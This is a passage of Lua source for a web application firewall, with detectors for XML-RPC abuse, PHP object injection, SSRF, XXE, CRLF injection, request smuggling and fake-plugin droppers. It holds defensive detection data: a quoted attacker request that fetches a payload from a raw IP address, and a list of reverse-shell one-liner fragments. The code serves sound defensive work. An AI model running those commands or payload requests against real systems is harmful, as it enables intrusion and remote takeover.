        j = q + 1
      end
      if not e then break end
      if c1 == 47 then                                        -- </methodName>
        if lb:find("^</methodname[%s>]", lt) then close_name() end
      elseif lb:byte(e - 1) == 47 and lb:find("^<methodname[%s/]", lt) then
        nb = 0                                                -- <methodName/>
        close_name()
      end
      nb = 0
      pos = e + 1
    end
  end
  return names
end
_M.xmlrpc_method_names = xmlrpc_method_names

function _M.detect_xmlrpc_probe(uri, method, body, ip, args, headers)
  uri = lower(uri or "")
  method = lower(method or "get")

  if not has(uri, "/xmlrpc.php") then return nil end
  if method ~= "post" then return nil end
  if not body or body == "" then return nil end

  if is_known_legit_xmlrpc(uri, args or "", headers, body, ip) then
    return nil
  end

  local pingback = false
  local names = xmlrpc_method_names(body)
  for _, m in ipairs(names) do
    if m == "system.multicall" then return "AUTH_WP_XMLRPC_MULTICALL" end
    if m == "pingback.ping" then pingback = true end
  end
  -- A multicall's own calls are strings in its params; the body-wide match
  -- the rule always had stays for them (and for anything the reader misses).
  local nb = normalize(cap(body, CFG.max_scan_len))
  if has(nb, "system.multicall") then return "AUTH_WP_XMLRPC_MULTICALL" end
  -- Second value: a REAL pingback, i.e. pingback.ping is the call IXR
  -- dispatches (the last name) AND the edge saw the whole body
  -- (body_was_cut): IXR calls the last name of the WHOLE body, and a name
  -- past the cut (a padded wp.getUsersBlogs behind a decoy pingback.ping) is
  -- one the edge never sees. The words anywhere else (a param of another
  -- call) still tag the request, but are not one (cfm_waf.lua step 26).
  if pingback or has(nb, "pingback.ping") then
    return "AUTH_WP_XMLRPC_PINGBACK", (not body_was_cut(body, headers)) and names[#names] == "pingback.ping"
  end
  -- The edge reads the first XMLRPC_HIDDEN_LEN (waf_body_max_len) bytes of
  -- a body. A cut body with no name in them, or whose last visible name is
  -- not a call that carries a big body (XMLRPC_BIG_CALLS: a decoy name, the
  -- real one past the cut), was padded there: the method name is the first
  -- child of <methodCall>, and every client writes it in the first hundred
  -- bytes or so. Reported, not blocked (cfm_waf.lua). Known limit: a decoy
  -- that IS a big call (`wp.uploadFile` up front, system.multicall past the
  -- cut) reads as that call, and nothing here sees the real one; only the
  -- 512 rate limit applies. Closing it needs the part of the body past the
  -- cut (a plain `</methodName` count over it).
  if #body >= XMLRPC_HIDDEN_LEN and not XMLRPC_BIG_CALLS[names[#names] or ""] then
    return "AUTH_WP_XMLRPC_HIDDEN_METHOD"
  end

  return nil
end

-- ===== 329 and 333: Joomla's and Akeeba's own requests (line 2528)
-- Akeeba Restore endpoints round-trip the engine's own state as a base64-encoded
-- PHP-serialized object in the `factory` POST field on EVERY extraction step. That
-- blob IS a genuine O:N:"…" object, so the object-injection detector (rule 329)
-- cannot tell it from an attack by shape — it must exclude these endpoints by
-- context. Akeeba Restore drives Joomla core updates (com_joomlaupdate/extract.php,
-- restore.php, finalisation.php) AND Akeeba Backup restores (com_akeeba* /
-- restore.php, finalisation.php). FP seen 2026-07-17: a legit Joomla admin doing
-- `option=com_joomlaupdate&task=update.install` was blocked+ban-listed on every
-- extract.php step (the WordPress-cookie unauth gate does not recognise a Joomla
-- admin session, so the request looked "unauth"). `has`/`lower` are plain-substring
-- + lowercase; the check is uri-only and runs before any body normalisation.
local function _is_akeeba_restore_endpoint(uri)
  local u = lower(uri or "")
  if has(u, "com_joomlaupdate/") and
     (has(u, "extract.php") or has(u, "restore.php") or has(u, "finalisation.php")) then
    return true
  end
  if has(u, "com_akeeba") and
     (has(u, "restore.php") or has(u, "finalisation.php")) then
    return true
  end
  return false
end
_M.is_akeeba_restore_endpoint = _is_akeeba_restore_endpoint

-- Joomla 5.4+ automated core updates. The Joomla.org update server (UA
-- "Joomla.org Automated Updates Server") drives the SAME extraction script
-- through the site's FRONT controller — Joomla's index.php does
--     if (!empty($_GET['jautoupdate']) && is_file(…/com_joomlaupdate/update.php)) {
--         require_once …/com_joomlaupdate/extract.php; die(); }
-- and extract.php reads only $_REQUEST['password'|'instance'|'task'], where
-- `instance` is base64(serialize(ZIPExtraction)) — a genuine object marker. So
-- rule 329 blocked it and the WAF_RCE autoblock fleet-banned the update server
-- (FP 2026-09-21, a Joomla site). The Akeeba carve-out above keys on the admin-side
-- extract.php path; here that would not do: every Joomla request is
-- /index.php, and `?jautoupdate=1` is attacker-appendable (WordPress ignores
-- it and hands the body to its plugins). So the discriminator is the PAYLOAD:
-- every parameter must be one extract.php reads, `task` one of its three
-- verbs, the other values free of any object marker, and every object in
-- `instance` a class extract.php itself allows (its unserialize() passes
-- allowed_classes = [ZIPExtraction, stdClass]) — no gadget chain on any other
-- app, where ZIPExtraction doesn't even exist. Whatever it can't vouch for (a
-- body the WAF only saw part of, a non-form body, a value that doesn't decode,
-- a marker it can't parse) falls through to the detector, which runs as before.
local JOOMLA_AUTOUPDATE_PARAMS = { jautoupdate = true, password = true, instance = true, task = true }
local JOOMLA_AUTOUPDATE_TASKS  = { startExtract = true, stepExtract = true, finalizeUpdate = true }
local JOOMLA_EXTRACT_CLASSES   = { zipextraction = true, stdclass = true }

-- Any O:/C: object, E: enum (PHP 8.1) or r:/R: reference marker in a
-- serialized string, either case, ANYWHERE (string contents included). These
-- are the deserialization-gadget entry points; a value that carries none is
-- inert to unserialize().
local function _has_serialized_gadget(s)
  s = lower(s or "")
  for i in s:gmatch("()[oceCRr]:%d") do
    if s:match('^[ocer]:%d+:"', i) or s:match('^[rR]:%d+;', i) then return true end
  end
  return false
end

-- True when every object / custom-object marker in the serialized string s
-- (O:N:"Class" or C:N:"Class", either case, ANYWHERE — string contents too)
-- names a class in `allowed`. The name is read as PHP reads it — exactly N
-- bytes, then a closing quote — and a marker it can't parse that way
-- (O:+4:"X", a length that overruns) fails. An E:/r:/R: marker (enum,
-- reference) never appears in a ZIPExtraction blob, so any of those disqualify.
local function _serialized_objects_only(s, allowed)
  if s:match("[Ee]:%d+:\"") or s:match("[rR]:%d+;") then return false end
  for i in s:gmatch("()[OoCc]:[%d+%-]") do
    local n, q = s:match('^[OoCc]:(%d+):"()', i)
    n = tonumber(n)
    if not n then return false end
    local name = s:sub(q, q + n - 1)
    if #name ~= n or s:sub(q + n, q + n) ~= '"' or not allowed[lower(name)] then return false end
  end
  return true
end

-- A non-instance allowlisted value (password / jautoupdate) must carry no
-- serialized gadget at all — RAW or base64'd. detect_php_object_injection is
-- not enough: its base64 branch only decodes a candidate that STARTS with a
-- base64'd `O:`/`C:` (the `Tzo`/`Qzo` prefix), so an object nested one byte
-- into an array (`a:1:{s:1:"a";O:4:"Evil":…}`) base64'd slips past it — and the
-- carve-out would then wave the whole request, instance blob included, past
-- rule 329's block (review round 2). So decode the WHOLE canonical-base64
-- value and scan all of it, the same decode PHP's base64_decode would get.
local function _param_carries_object(v)
  if v == "" then return false end
  if _has_serialized_gadget(v) then return true end
  if #v % 4 == 0 and v:match("^[%w%+/]*=?=?$") then
    local dec = ngx.decode_base64(v)
    if dec and _has_serialized_gadget(dec) then return true end
  end
  return false
end

function _M.is_joomla_autoupdate_request(uri, args, body, headers)
  local a = args or ""
  if not has(a, "jautoupdate") then return false end
  if (uri or ""):sub(-10) ~= "/index.php" then return false end
  local b = body or ""
  headers = headers or {}
  local raw_cl = headers["content-length"] or headers["Content-Length"]
  if type(raw_cl) == "table" then return false end   -- nginx 400s this anyway
  local cl = tonumber(header_string(raw_cl))
  if b ~= "" or (cl and cl > 0) then
    -- The WAF reads a capped prefix of the body: a value cut short could hide a
    -- class past the cap, so only a body seen WHOLE qualifies — and only a form
    -- body, which is what PHP parses into $_POST and all this parser reads.
    if cl ~= #b then return false end
    local ct = lower(header_string(headers["content-type"] or headers["Content-Type"]))
    if not has(ct, "application/x-www-form-urlencoded") then return false end
  end
  local query, form = _form_pairs(a, {}), _form_pairs(b, {})
  local routed = false
  for _, kv in ipairs(query) do
    -- Joomla routes on $_GET only; PHP keeps the last duplicate.
    if kv[1] == "jautoupdate" then routed = (kv[2] ~= "" and kv[2] ~= "0") end
  end
  if not routed then return false end
  -- Exactly one copy of each parameter across query and body: extract.php's
  -- requests never repeat one, so there is no "which copy does PHP use" to get
  -- wrong. A key PHP would rewrite (a NUL, a leading space, `.`, `[`) is not
  -- an exact allowlisted name, so it disqualifies the request too.
  local seen, has_task = {}, false
  for _, list in ipairs({ query, form }) do
    for _, kv in ipairs(list) do
      local k, v = kv[1], kv[2]
      if not JOOMLA_AUTOUPDATE_PARAMS[k] or seen[k] then return false end
      seen[k] = true
      if k == "instance" then
        -- Canonical base64 only (padding at the very end), so what we decode is
        -- what PHP decodes: nginx's decoder stops at the first `=`, while PHP's
        -- non-strict base64_decode() skips it and carries on — `b64(clean)=b64(gadget)`
        -- would show us only the clean half. PHP also skips whitespace and any
        -- stray byte; those fail this match instead of being decoded differently.
        if #v % 4 ~= 0 or not v:match("^[%w%+/]*=?=?$") then return false end
        local dec = ngx.decode_base64(v)
        if not dec or not _serialized_objects_only(dec, JOOMLA_EXTRACT_CLASSES) then return false end
      elseif k == "task" then
        -- Exact-matched to extract.php's three verbs; no room for a payload.
        if not JOOMLA_AUTOUPDATE_TASKS[v] then return false end
        has_task = true
      else
        -- password / jautoupdate: must carry no serialized gadget, raw or
        -- base64'd (a WordPress plugin that unserialize()s the param is the
        -- threat; ZIPExtraction doesn't exist there).
        if _param_carries_object(v) then return false end
      end
    end
  end
  return has_task
end

-- ===== 329 and 333: what stood above detect_php_object_injection(), which is still there (line 2682)
-- [R2] Unauthenticated PHP object injection (deserialization -> RCE). Closes the
-- 153-site object-injection exposure (kirki/jet-engine/woodmart/
-- better-search-replace/fusion …) WITHOUT a per-plugin endpoint list: a PHP
-- serialized OBJECT marker in an UNAUTHENTICATED request is near-zero FP, because
-- legit serialized blobs (WooCommerce/Elementor/WPML) ride AUTHENTICATED
-- admin-ajax and carry the WP logged-in cookie. Stronger than rule 306
-- (WAF_SERIALIZE, challenge, ARGS-ONLY): scans args AND body, and decodes base64
-- object blobs (closing rule 304's logonly B64_OBJ_INJECT gap). Emits WAF_RCE
-- (already armed) at block.
--
-- The AUTHENTICATED case is deliberately left to rule 306 at `challenge` — an
-- exploit tool can't solve the JS challenge, and a real admin passing a legit
-- serialized blob is only challenged, never blocked/banned.
--
-- The Akeeba Restore endpoints (see _is_akeeba_restore_endpoint) are excluded at
-- the call site: they legitimately transport a base64 serialized object every step.
--
-- `nab` is the shared, memoized normalized+lowercased args+body (get_norm_ab()),
-- so this rule adds NO extra normalization pass. The UNAUTH gate lives at the
-- call site (so an authenticated request skips even nab materialisation). `args`
-- and `body` are the RAW surfaces, used only for the case-sensitive base64 scan.

-- ===== 701 (line 2757)
-- ─────────────────────────────────────────────────────────────────────────────
-- RESEARCH ADDITIONS – ARGS / BODY INJECTION CHECKS
-- ─────────────────────────────────────────────────────────────────────────────

-- [top-9a] SSRF via dangerous protocol schemes and IP obfuscation.
-- Source: uusec universal-attack.lua (protocol list + IP obfuscation patterns).
-- Notes:
--   * Only flag schemes that are never legitimate in form parameter values.
--     http:// and https:// are intentionally excluded (redirect/callback params).
--   * IP obfuscation checks are narrow to avoid FP: octal, hex, and decimal
--     longform IPs inside :// scheme context only.
function _M.detect_ssrf_proto(args, body, _ns)
  local s = _ns or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if s == "" then return nil end

  if has(s, "file://")        then return "SSRF_FILE" end
  if has(s, "gopher://")      then return "SSRF_GOPHER" end
  if has(s, "dict://")        then return "SSRF_DICT" end
  if has(s, "ldap://")        then return "SSRF_LDAP" end
  if has(s, "ldaps://")       then return "SSRF_LDAPS" end
  if has(s, "tftp://")        then return "SSRF_TFTP" end
  -- Coinminer pool URL scheme. Folded into rule 701 (rather than added as
  -- part of a future X2 detector) per the X2/rule-701 design call recorded
  -- in docs/waf.md row 16. X2 will then cover only the tool/pool fingerprints.
  if has(s, "stratum+tcp://") then return "SSRF_STRATUM" end
  if has(s, "stratum+ssl://") then return "SSRF_STRATUM" end
  -- sftp:// and ftp:// in param values are suspicious but occur in some
  -- legitimate file-picker integrations; tag them differently for easier triage
  if has(s, "sftp://")   then return "SSRF_SFTP" end
  if has(s, "ftp://")    then return "SSRF_FTP" end

  -- Octal IPv4 notation: 0177.0.0.1 = 127.0.0.1
  -- Restrict to URL-host context (://) to avoid ad/tracking token false positives.
  if s:match("://0[0-7]+%.0[0-7]+%.0[0-7]+%.0[0-7]+") then
    return "SSRF_OCTAL_IP"
  end
  -- Hex IPv4: 0x7f000001
  if s:match("://0x[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]%f[^0-9a-f]") then
    return "SSRF_HEX_IP"
  end
  -- Decimal longform IP inside a URL: ://2130706433 (= 127.0.0.1). Only a
  -- value an IPv4 address can be (<= 4294967295): a 10-digit number above it
  -- is no address, and a shop admin searching `https://4932498770` (a phone
  -- number pasted into the link box) was challenged for it (2026-11-16).
  for d in s:gmatch("://([0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9])%f[^0-9]") do
    if tonumber(d) <= 4294967295 then return "SSRF_DWORD_IP" end
  end

  return nil
end

-- Whether a post's link to `file:///C:/Users/` may be let go (ssrf_proto_tag): PHP reads
-- `file:///C:/Users/../../etc/passwd` on Linux, so not where anything in the text is a way
-- up, a base for a path elsewhere, or becomes one in an app that works on it once more
-- (decodes entities, strips slashes, tags or odd bytes). The whole text is looked at: a
-- quote in it may be part of the path to the app. A list of the known ways, not a proof.
function _M.file_link_plain(s)
  -- a browser drops a tab or a line end inside an address
  if s:find("[%c\\]") then s = s:gsub("%c+", ""):gsub("\\[tnrf]", "") end
  s = s:gsub("amp;", "") -- `&amp;#46;` is `&#46;` once decoded
  if s:find("%%%x%x") or s:find("\\%w") or s:find("&#", 1, true) or s:find("&num", 1, true) or s:find("&percnt", 1, true) or s:find("&period", 1, true)
    or s:find("&sol", 1, true) or s:find("&bsol", 1, true) or s:find("&tab", 1, true) or s:find("&newline", 1, true)
    or s:find("<base", 1, true) or s:find("&lt;base", 1, true) or s:find(":base", 1, true) then return false end
  -- two dots and a slash with nothing but signs, spaces, entities or bytes past ASCII
  -- between them; then the same without the tags (`.<b>./`). A `<` ends the first, or the
  -- end of a sentence would be one (`...</p>`).
  s = s:gsub("&lt;", "<"):gsub("&gt;", ">"):gsub("&%w*;", "")
  if s:find("%.[^%w./<]*%.[^%w./<]*[/\\]") then return false end
  s = s:gsub("<[^<>]*>", "")
  return not s:find("%.[^%w./]*%.[^%w./]*[/\\]")
end

-- What rule 701 makes of a hit of detect_ssrf_proto: its tag, or nil when all it stands
-- on is one of three things ordinary content carries (docs/waf.md FP case 15):
--   * a JavaScript stack frame, `(file:///srv/app/x.js:10:5)`: a page scanner posts them
--     in its report. Only a path of letters, digits and `_./-` that ends in a script's
--     name, line and column: it names no file to read;
--   * a post's link to a file on its author's own PC (`<a href="file:///C:/Users/..."`),
--     where file_link_plain;
--   * a phone number, `tel://2102345678`. Only behind `tel`, and only in decimal: a server
--     speaks too many other schemes to name those that are harmless.
-- Neither `file://` is let go where `../` or `..\` stands anywhere in the text.
-- Only what makes each one match is taken out, never what stands around it, and the rest is
-- read again as before: the next `file://`, then every other scheme, then the numbers.
-- ftp_ok: an ftp:// here is a plugin's own setting, and hides no number behind a `file://`.
function _M.ssrf_proto_tag(tag, s, ftp_ok)
  if tag == "SSRF_FILE" then
    if s:find("../", 1, true) or s:find("..\\", 1, true) then return tag end
    s = s:gsub("%(file://(/[a-z0-9_./%-]*%.js:%d+:%d+%))", "( %1")
    if s:find("file:///%a:/users/") and _M.file_link_plain(s) then
      s = s:gsub("(<a[%s+][^<>]-href=\\?[\"'])file://(/%a:/users/)", "%1 %2")
    end
    if ftp_ok then s = s:gsub("%f[%a]ftp://", " ") end
    tag = _M.detect_ssrf_proto(nil, nil, s)
  end
  if tag ~= "SSRF_DWORD_IP" then return tag end
  s = s:gsub("%f[%w]tel://(%d)", "tel %1")
  return _M.detect_ssrf_proto(nil, nil, s)
end

-- ===== 303, 307 and 605 (line 2857)
-- [top-9b] JavaScript prototype pollution.
-- Source: uusec universal-attack.lua.
-- __proto__ and constructor.prototype in JSON bodies or args are the two
-- canonical pollution vectors in Node.js/JS backend frameworks.
function _M.detect_js_proto(args, body, _ns)
  local s = _ns or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if s == "" then return nil end

  if has(s, "__proto__") then return "JS_PROTO_PROTO" end
  if has(s, "constructor") and (has(s, ".prototype") or has(s, "[prototype")) then
    return "JS_PROTO_CONSTRUCTOR"
  end

  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- RESEARCH ADDITIONS – BODY CHECKS
-- ─────────────────────────────────────────────────────────────────────────────

-- [top-10a] XXE – XML External Entity injection.
-- Source: uusec xxe-attack.lua.
-- Only scans XML / form-encoded / text bodies.  Checks for SYSTEM or PUBLIC
-- entity declarations which are the canonical XXE primitives.
function _M.detect_xxe(body, headers)
  if not body or body == "" then return nil end

  headers = headers or {}
  local ct = lower(headers["content-type"] or headers["Content-Type"] or "")

  -- Skip clearly non-XML binary / JSON bodies to limit false positives
  if ct ~= ""
     and not has(ct, "xml")
     and not has(ct, "text/")
     and not has(ct, "application/x-www-form-urlencoded") then
    return nil
  end

  local bl = lower(cap(body, CFG.max_scan_len))

  if (has(bl, "<!doctype") or has(bl, "<!entity")) and has(bl, "system") then
    return "XXE_SYSTEM"
  end
  if has(bl, "<!entity") and has(bl, "public") then
    return "XXE_PUBLIC"
  end

  return nil
end

-- An external entity or external DTD in the body (lowercased, capped): the
-- `<!ENTITY name SYSTEM "…">` / `<!ENTITY name PUBLIC "…" "…">` (a parameter
-- entity `<!ENTITY % name SYSTEM …>` too) an XXE needs, or a DOCTYPE naming
-- an external DTD by SYSTEM (`<!DOCTYPE r SYSTEM "http://…/x.dtd">`, the
-- out-of-band XXE / SSRF probe with no ENTITY in the body). A DOCTYPE PUBLIC
-- (SVG / XHTML's w3.org DTD) is not counted. Rule 307 blocks only on this;
-- its looser matches stay at challenge_v2.
function _M.xxe_external_entity(body)
  if not body or body == "" then return false end
  local bl = lower(cap(body, CFG.max_scan_len))
  local init = 1
  while true do
    local s, e = bl:find("<!doctype", init, true)
    if not s then break end
    local decl = bl:sub(e + 1, e + 400):match("^[^>%[]*")
    -- (HTML5's legacy doctype, `<!DOCTYPE html SYSTEM "about:legacy-compat">`,
    -- names no DTD.)
    if decl:find("%s+system%s*[\"']") and not decl:find("about:legacy-compat", 1, true) then return true end
    init = e + 1
  end
  init = 1
  while true do
    local s, e = bl:find("<!entity", init, true)
    if not s then return false end
    local decl = bl:sub(e + 1, e + 400):match("^[^>]*")
    if decl:find("%s+system%s*[\"']") or decl:find("%s+public%s*[\"']") then return true end
    init = e + 1
  end
end

-- s holds a CR or LF, then only non-word bytes, then `kw` (a pattern):
-- the linear form of s:find("[\r\n]%W*" .. kw). That pattern restarted from
-- every CR/LF and ran its `%W*` over the whole non-word run after it, so a
-- body of newlines was quadratic. A CR/LF and the keyword are joined by
-- non-word bytes only when the CR/LF lies in the non-word run that ends
-- right before the keyword, so walk back from each keyword over that run.
local function crlf_then(s, kw)
  local init = 1
  while true do
    local ks = s:find(kw, init)
    if not ks then return false end
    local j = ks - 1
    while j >= 1 do
      local c = s:byte(j)
      if c == 13 or c == 10 then return true end
      if (c >= 48 and c <= 57) or (c >= 65 and c <= 90) or (c >= 97 and c <= 122) then break end
      j = j - 1
    end
    init = ks + 1
  end
end
_M.crlf_then = crlf_then

-- [top-10b] CRLF / HTTP response-splitting injection.
-- Source: uusec http-response-splitting.lua.
-- Checks for CR or LF followed by a header name in args and body.
-- Also checks for URL-encoded %0d%0a sequences.
function _M.detect_crlf_injection(args, body)
  -- Cap args and body independently so a padded query string can't evict the
  -- body from CRLF-injection detection (audit F09; this detector builds its
  -- own scan surface rather than taking the shared get_norm_ab string).
  local a = cap(args or "", CFG.max_scan_len)
  local b = cap(body or "", CFG.max_scan_len)
  local s = a .. "&" .. b
  if s == "" then return nil end

  -- Lowercase once and match the header names against the lowercased copy.
  -- Response headers are conventionally capitalized (Set-Cookie:, Location:),
  -- so a raw newline + capitalized header name must still trip the raw branch
  -- (audit F34; the raw branch used to match the lowercase literals against the
  -- unlowered `s` and missed canonical casing). lower() leaves CR/LF bytes
  -- untouched, so the [\r\n] anchor is unaffected. `sl` is the full surface
  -- (args+body); `al` is the args-only surface used for the FP-prone headers.
  local sl = lower(s)
  local al = lower(a)

  -- Content-Type / Content-Length are LOW-IMPACT response-splitting targets and
  -- the dominant FP source: they appear legitimately in request BODIES all the
  -- time — every multipart/form-data part header, and page-builder / API / oEmbed
  -- save payloads that embed HTTP header text (a wp-admin/admin-ajax page-builder
  -- POST carrying `\r\nContent-Type:` in its data tripped CRLF_CONTENT_TYPE — a
  -- confirmed FP against a logged-in admin, 2026-07). A request-BODY param is
  -- essentially never reflected into a *response* Content-Type/Length header, so
  -- scope these two to the ARGS surface only (query-string reflection is the real
  -- vector). Set-Cookie / Location are HIGH-impact (session fixation / open
  -- redirect) and CAN be reflected from a body, so they stay full-surface
  -- (args+body). This GENERALISES — and subsumes — the earlier multipart-only
  -- carve-out (#1109): a body Content-Type is now tolerated whether or not the
  -- request is multipart, so no request Content-Type header inspection is needed.

  -- Raw CR/LF followed by a header keyword
  if crlf_then(al, "content%-type%s*:")   then return "CRLF_CONTENT_TYPE" end
  if crlf_then(al, "content%-length%s*:") then return "CRLF_CONTENT_LENGTH" end
  if crlf_then(sl, "set%-cookie%s*:")     then return "CRLF_SET_COOKIE" end
  if crlf_then(sl, "location%s*:")        then return "CRLF_LOCATION" end

  -- URL-encoded CRLF sequences. Content-Type stays args-scoped here too (else a
  -- body carrying a literal `%0a` before `Content-Type:` re-trips the same FP as
  -- CRLF_URL_ENCODED); Set-Cookie / Location decode the full surface.
  if has(sl, "%0d%0a") or has(sl, "%0a") then
    local function decode(x)
      return (x:gsub("%%0d%%0a", "\r\n"):gsub("%%0d", "\r"):gsub("%%0a", "\n"))
    end
    local decoded = decode(sl)
    if crlf_then(decode(al), "content%-type%s*:") or
       crlf_then(decoded, "set%-cookie%s*:")      or
       crlf_then(decoded, "location%s*:")         then
      return "CRLF_URL_ENCODED"
    end
  end

  return nil
end

-- ===== 606 (line 4114)
-- [top-10c] HTTP request smuggling – verb embedded in args / body.
-- Source: uusec http-request-smuggling.lua.
-- Attackers embed a second HTTP request line inside a parameter value to inject
-- a request past a frontend proxy.  Matches: VERB<space>PATH<space>HTTP/N
-- HTTP methods whose "VERB <path> HTTP/n" shape inside a parameter value
-- signals a smuggled request line. Module-scope (not rebuilt per call). Lua
-- patterns have no `(a|b|c)` alternation, so each verb is tested at a word
-- boundary rather than in a fake alternation group. [audit F12]
local SMUG_VERBS = {
  "get", "post", "head", "put", "delete", "options", "patch", "connect",
  "trace", "track", "propfind", "proppatch", "mkcol", "copy", "move",
  "lock", "unlock",
}

function _M.detect_http_smuggling(args, body)
  local function smug_check(s)
    if not s or s == "" then return nil end
    -- Lowercase FIRST. A smuggled request line is normally "GET /x HTTP/1.1"
    -- (uppercase), so the old case-sensitive " http/" prefilter never matched
    -- — the rule was doubly dead (case + the `|` alternation below). [F12]
    local sl = lower(s)
    if not (has(sl, " http/") or has(sl, "%20http/") or has(sl, "+http/")) then
      return nil
    end
    -- "VERB <path> HTTP/n" where VERB is a known method at a word boundary.
    -- Only runs on the rare strings that passed the http/ gate above, so the
    -- per-verb find loop is negligible.
    for _, verb in ipairs(SMUG_VERBS) do
      -- Require the request-target to start with "/" (origin-form, the form a
      -- smuggled line takes inside a param). This rejects English prose such
      -- as "connect to http/2" / "options for http/2" where the middle token
      -- is a word, not a path — a genuine FP source at logonly. [review F12]
      local pat = "%f[%a]" .. verb .. "%s+/[^%s]*%s+http/%d"
      local init = 1
      while true do
        local s_pos, e_pos = sl:find(pat, init)
        if not s_pos then break end
        -- Pasted-access-log carve-out [FP 2026-07-21]: support tickets, forum
        -- posts and CMS articles routinely quote combined/common-log lines —
        --   1.2.3.4 - - [21/Jul/2026:11:36:13 +0300] "GET /x HTTP/1.1" 200 26307
        -- which IS a literal request line inside a body. The log fingerprint
        -- is unambiguous: the line sits in double quotes AND is immediately
        -- followed by a 3-digit status. Skip that occurrence only — a bare
        -- smuggled line (the actual attack shape) has neither. Raw quotes
        -- only (the FP surface is multipart/raw bodies); a %22-encoded paste
        -- inside args still flags — extend here if that ever bites.
        local quoted = s_pos > 1 and sl:sub(s_pos - 1, s_pos - 1) == '"'
        local log_tail = sl:find('^[%d%.]*"%s+%d%d%d%f[%D]', e_pos + 1) ~= nil
        if not (quoted and log_tail) then
          return "SMUG_" .. verb:upper()
        end
        init = e_pos + 1
      end
    end
    return nil
  end

  local t = smug_check(args)
  if t then return t end
  t = smug_check(body)
  if t then return t end
  return nil
end

-- ===== 440 (line 7067)
-- ─────────────────────────────────────────────────────────────────────────────
-- PHASE 1 — webshell delivery + reverse shell + webshell ping (W1 / R1 / B5)
--
-- Landed at logonly per the rollout playbook in docs/waf.md, then promoted on a
-- one-week `cfm webtop waf hit-rates` sample: the webshell drop-path (W1) and
-- ping (B5) rules now ship at `challenge`, and the proper-noun subset of drop
-- names ships at `block` (rule 413). Promote further only on fresh evidence.
-- ─────────────────────────────────────────────────────────────────────────────

-- detect_plugin_dropper_cmd: the command call of a fake-plugin dropper, made
-- straight to the plugin's own PHP file once the upload has landed (a site on
-- titan, 2026-11-04, from the IP that had just logged in with a stolen
-- password and uploaded the plugin):
--   GET /wp-content/plugins/wp-m9xxwfjz24/wp-m9xxwfjz24.php?task=download&url=http://151.245.195.51/bog
--   GET /wp-content/plugins/wp-m9xxwfjz24/wp-m9xxwfjz24.php?task=run
-- Not one request to a PHP file under plugins/ or mu-plugins/ carried a
-- `task` field in the October / November domlogs of seven nodes outside that
-- attack, so the field on that path is the marker: `task=download` with a
-- `url` field holding a URL ("DOWNLOAD"), or `task=run` ("RUN"). Fields are
-- read as PHP registers them ($_GET, and $_POST for a form body: a backdoor
-- reads $_REQUEST as often as $_GET), every value tested, case and blanks
-- ignored (the safe side). PATH_INFO after the .php still runs that file.
-- A form body padded past waf_body_max_len is not read whole, so only the
-- query is certain
-- (docs/waf.md, rule 440 "Not covered").
do
  local DROPPER_FIELDS = { task = true, url = true }
  -- The script PHP runs must be the file under the plugin directory: a .php
  -- before that segment (`/index.php/wp-content/plugins/…`) is a front
  -- controller with PATH_INFO, not a plugin file.
  local function plugin_php_path(uri)
    local p = lower(uri or "")
    local a = p:find("/wp-content/plugins/", 1, true)
    local b = p:find("/wp-content/mu-plugins/", 1, true)
    local s = (a and b) and math.min(a, b) or a or b
    if not s then return false end
    if p:sub(1, s):find("%.php") then return false end
    local rest = p:sub(s)
    return rest:find("%.php$") ~= nil or rest:find("%.php/") ~= nil
  end
  local function norm(v) return lower((tostring(v or ""):gsub("^%s+", ""):gsub("%s+$", ""))) end
  function _M.detect_plugin_dropper_cmd(uri, method, args, body, headers)
    if not plugin_php_path(uri) then return nil end
    if (args == nil or args == "") and (body == nil or body == "") then return nil end
    local f = _M.php_request_fields(lower(method or "get"), args or "", body or "", headers or {}, DROPPER_FIELDS)
    local tasks = f.task
    if not tasks then return nil end
    local has_url = false
    for _, u in ipairs(f.url or {}) do
      if norm(u):find("^[a-z][a-z0-9+.-]*://") then has_url = true; break end
    end
    local run = false
    for _, t in ipairs(tasks) do
      t = norm(t)
      if t == "download" and has_url then return "DOWNLOAD" end
      if t == "run" then run = true end
    end
    if run then return "RUN" end
    return nil
  end
end

-- ===== 322 to 327 and 702 (line 7129)
-- REVERSE_SHELL_PATTERNS — literal substrings of well-known reverse-shell
-- one-liners. Each entry is { needle, tag }. The needles are intentionally
-- specific (multi-token) so they don't match prose like "import socket"
-- alone in a forum post body.
--
-- Sources: PayloadsAllTheThings reverse-shell cheatsheet, GTFOBins,
-- HighOn.Coffee one-liners, observed AbuseIPDB samples 2026-04..05.
-- Patterns are deliberately multi-token so they don't fire on prose like
-- "import socket" or "fsockopen(" alone (both common in tutorial pages that
-- get scraped through the proxy). Each entry must contain at least one
-- shell metacharacter or argument that signals invocation, not just the API
-- name.
local REVERSE_SHELL_PATTERNS = {
  -- bash /dev/tcp redirection — "bash -i >& /dev/tcp/host/port" and variants.
  { "bash -i >& /dev/tcp/",                  "BASH_TCP" },
  { "bash -i >&/dev/tcp/",                   "BASH_TCP" },
  { "bash -i &>/dev/tcp/",                   "BASH_TCP" },
  { "exec 196<>/dev/tcp/",                   "BASH_FD_TCP" },
  { "exec 5<>/dev/tcp/",                     "BASH_FD_TCP" },

  -- Plain /dev/tcp redirection (file-descriptor variant); the leading "/"
  -- byte avoids matching prose "dev/tcp" mentions.
  { ">/dev/tcp/",                            "DEV_TCP_REDIR" },
  { "</dev/tcp/",                            "DEV_TCP_REDIR" },

  -- python -c reverse shells. Both quote styles (the proxy also sees URL-
  -- decoded variants thanks to scan_str's double-decode).
  { "python -c 'import socket",              "PY_SOCKET" },
  { 'python -c "import socket',              "PY_SOCKET" },
  { "python3 -c 'import socket",             "PY_SOCKET" },
  { 'python3 -c "import socket',             "PY_SOCKET" },
  { "import pty;pty.spawn",                  "PY_PTY" },

  -- perl / ruby one-liners.
  { "perl -e 'use socket",                   "PERL_SOCKET" },
  { 'perl -e "use socket',                   "PERL_SOCKET" },
  { "ruby -rsocket -e",                      "RUBY_SOCKET" },

  -- netcat / ncat / socat with the invocation flags that turn them into
  -- reverse shells. Bare "nc" is too common to match alone.
  { "nc -e /bin/",                           "NC_EXEC" },
  { "ncat -e /bin/",                         "NCAT_EXEC" },
  { "nc.traditional -e",                     "NC_EXEC" },
  { "socat tcp-connect:",                    "SOCAT_CONNECT" },
